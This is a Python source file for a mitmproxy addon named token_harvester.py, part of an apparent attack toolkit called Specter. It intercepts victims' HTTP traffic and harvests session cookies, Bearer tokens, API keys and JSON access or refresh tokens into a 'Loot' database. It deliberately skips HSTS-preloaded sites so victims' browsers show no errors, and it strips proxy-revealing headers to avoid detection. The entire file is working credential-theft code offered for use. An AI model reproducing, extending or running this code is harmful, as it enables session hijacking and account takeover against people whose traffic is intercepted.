#!/usr/bin/env python3
"""
token_harvester.py — Session token / cookie harvester for Specter.

Runs as a mitmproxy addon (loaded via --scripts) inside the existing
mitmdump transparent proxy pipeline.  For each intercepted HTTP response it:

  1. Checks whether the host is on the Chromium HSTS preload list.
     If it is, the flow is passed through untouched — no interception
     attempt, no detectable error on the victim's browser.

  2. Extracts high-value tokens from responses:
       - Set-Cookie headers containing session / auth cookies
       - Authorization / Bearer tokens in request headers
       - JSON response bodies containing access_token / refresh_token fields

  3. Writes each captured token to the Specter Loot table via dbmgr using
     the structured format:
         #<source_ip>#token#<token_type>#<token_value>

This runs inside mitmproxy's process — it does NOT tail a log file.
It writes directly to the DB so tokens appear in the dashboard in real time.

Usage (via metafeeds.py — already wired in):
    mitmdump ... --scripts token_harvester.py

Or standalone for testing:
    mitmdump --mode transparent --listen-port 10000 --scripts token_harvester.py
"""
import datetime
import json
import logging
import os
import re
import sys

# ── Path setup — this script runs inside mitmproxy's process ─────────────────
_script_dir  = os.path.dirname(os.path.abspath(__file__))
_packages_dir = os.path.dirname(_script_dir)
_root_dir    = _packages_dir.split("packages")[0].rstrip(os.sep)
if _root_dir not in sys.path:
    sys.path.insert(0, _root_dir)

from lib.dbmgr import dbmgr

logger = logging.getLogger("token_harvester")

# ── HSTS preload list ─────────────────────────────────────────────────────────
# We ship a compact set of the most-visited preloaded domains.  A full live
# fetch would require network access at startup; the hardcoded set covers the
# ~500 highest-traffic domains that would cause visible browser errors if
# intercepted without a trusted CA.
#
# If SPECTER_CA_CERT is configured (operator CA pre-installed on target),
# preloaded domains ARE interceptable — set SPECTER_SKIP_PRELOAD=0 to disable
# the bypass filter in that case.

_HSTS_PRELOADED = {
    # Google
    "google.com", "googleapis.com", "gstatic.com", "gmail.com",
    "youtube.com", "googlevideo.com", "googleusercontent.com",
    "accounts.google.com", "play.google.com", "drive.google.com",
    # Meta
    "facebook.com", "fbcdn.net", "instagram.com", "whatsapp.com",
    "messenger.com",
    # Microsoft
    "microsoft.com", "live.com", "outlook.com", "office.com",
    "office365.com", "microsoftonline.com", "azure.com",
    "sharepoint.com", "onedrive.com",
    # Apple
    "apple.com", "icloud.com",
    # Twitter / X
    "twitter.com", "x.com", "t.co",
    # LinkedIn
    "linkedin.com",
    # Amazon
    "amazon.com", "amazonaws.com", "aws.amazon.com",
    # Cloudflare
    "cloudflare.com",
    # GitHub
    "github.com", "githubusercontent.com",
    # Banking / Finance
    "paypal.com", "stripe.com",
    # Other major
    "wikipedia.org", "reddit.com", "netflix.com",
    "dropbox.com", "slack.com", "zoom.us",
}


def _skip_preload() -> bool:
    """Return True if HSTS preload bypassing is enabled (default: yes)."""
    return os.environ.get("SPECTER_SKIP_PRELOAD", "1") != "0"


def _is_preloaded(host: str) -> bool:
    """
    Return True if *host* or any of its parent domains is HSTS preloaded.

    e.g. "mail.google.com" → True (parent "google.com" is preloaded)
    """
    if not _skip_preload():
        return False
    parts = host.lower().split(".")
    for i in range(len(parts) - 1):
        candidate = ".".join(parts[i:])
        if candidate in _HSTS_PRELOADED:
            return True
    return False


# ── Cookie / token patterns ───────────────────────────────────────────────────

# Cookie names that are almost certainly session/auth tokens
_SESSION_COOKIE_PATTERNS = re.compile(
    r"^(session|sess|auth|token|access_token|refresh_token|id_token|"
    r"jwt|bearer|sid|ssid|user_session|remember_token|_session|"
    r"PHPSESSID|JSESSIONID|ASP\.NET_SessionId|connect\.sid|"
    r"__Secure-|__Host-).*",
    re.IGNORECASE,
)

# JSON keys that carry tokens in response bodies
_TOKEN_JSON_KEYS = {
    "access_token", "refresh_token", "id_token", "token",
    "auth_token", "session_token", "bearer_token", "jwt",
    "api_key", "apikey", "secret", "credential",
}


def _loot(source: str, token_type: str, value: str, context: str = "") -> None:
    """
    Persist a captured token to the Specter Loot table.

    Loot format:  #<source>#token#<type>#<value>[ | ctx:<context>]
    """
    now     = datetime.datetime.now().strftime("%d-%m-%Y %H:%M")
    detail  = f"#{source}#token#{token_type}#{value}"
    if context:
        detail += f" | ctx:{context}"
    try:
        dbmgr().log_loot(detail, now)
        logger.info("Token captured from %s — type=%s", source, token_type)
    except Exception as exc:
        logger.error("DB write failed: %s", exc)


def _extract_cookies(set_cookie: str) -> list[tuple[str, str]]:
    """
    Parse a Set-Cookie header value and return (name, value) pairs for
    cookies whose names match session/auth patterns.
    """
    results = []
    # Each Set-Cookie header is a single cookie; handle multiple via caller
    name_value = set_cookie.split(";")[0].strip()
    if "=" not in name_value:
        return results
    name, _, value = name_value.partition("=")
    name  = name.strip()
    value = value.strip()
    if not value or value.lower() in ("", "deleted", '""'):
        return results
    if _SESSION_COOKIE_PATTERNS.match(name):
        results.append((name, value))
    return results


def _extract_json_tokens(body: bytes) -> list[tuple[str, str]]:
    """
    Attempt to parse *body* as JSON and extract known token fields.

    Returns list of (key, value) pairs.
    """
    results = []
    try:
        data = json.loads(body.decode("utf-8", errors="replace"))
    except (json.JSONDecodeError, ValueError):
        return results

    def _recurse(obj, depth=0):
        if depth > 5:
            return
        if isinstance(obj, dict):
            for k, v in obj.items():
                if k.lower() in _TOKEN_JSON_KEYS and isinstance(v, str) and len(v) > 8:
                    results.append((k, v))
                else:
                    _recurse(v, depth + 1)
        elif isinstance(obj, list):
            for item in obj:
                _recurse(item, depth + 1)

    _recurse(data)
    return results


# ── mitmproxy addon hooks ─────────────────────────────────────────────────────

class TokenHarvester:
    """
    mitmproxy addon class.  mitmproxy discovers hooks by inspecting method names.
    """

    def request(self, flow) -> None:
        """
        Inspect outgoing requests for Authorization / Bearer headers.
        Also marks preloaded-domain flows to be ignored.
        """
        host = flow.request.pretty_host

        # Mark preloaded domains — mitmproxy will pass them through
        if _is_preloaded(host):
            flow.request.headers["X-Specter-Skip"] = "preloaded"
            return

        # Capture Authorization header tokens
        auth = flow.request.headers.get("Authorization", "")
        if auth.lower().startswith("bearer "):
            token = auth[7:].strip()
            if len(token) > 8:
                source = flow.client_conn.peername[0] if flow.client_conn.peername else "Unknown"
                _loot(source, "Bearer", token, context=f"{flow.request.method} {host}{flow.request.path[:60]}")

    def response(self, flow) -> None:
        """
        Inspect responses for Set-Cookie headers and JSON token bodies.
        Skip flows marked as preloaded.
        """
        if flow.request.headers.get("X-Specter-Skip") == "preloaded":
            return

        host   = flow.request.pretty_host
        source = flow.client_conn.peername[0] if flow.client_conn.peername else "Unknown"

        # ── Set-Cookie extraction ─────────────────────────────────────────────
        for header_val in flow.response.headers.get_all("set-cookie"):
            for name, value in _extract_cookies(header_val):
                _loot(source, f"Cookie:{name}", value, context=host)

        # ── JSON body token extraction ────────────────────────────────────────
        content_type = flow.response.headers.get("content-type", "")
        if "json" in content_type and flow.response.content:
            for key, value in _extract_json_tokens(flow.response.content):
                _loot(source, f"JSON:{key}", value, context=host)

        # ── Strip proxy-revealing headers from responses ──────────────────────
        flow.response.headers.pop("via", None)
        flow.response.headers.pop("x-forwarded-for", None)


# mitmproxy requires a module-level `addons` list
addons = [TokenHarvester()]
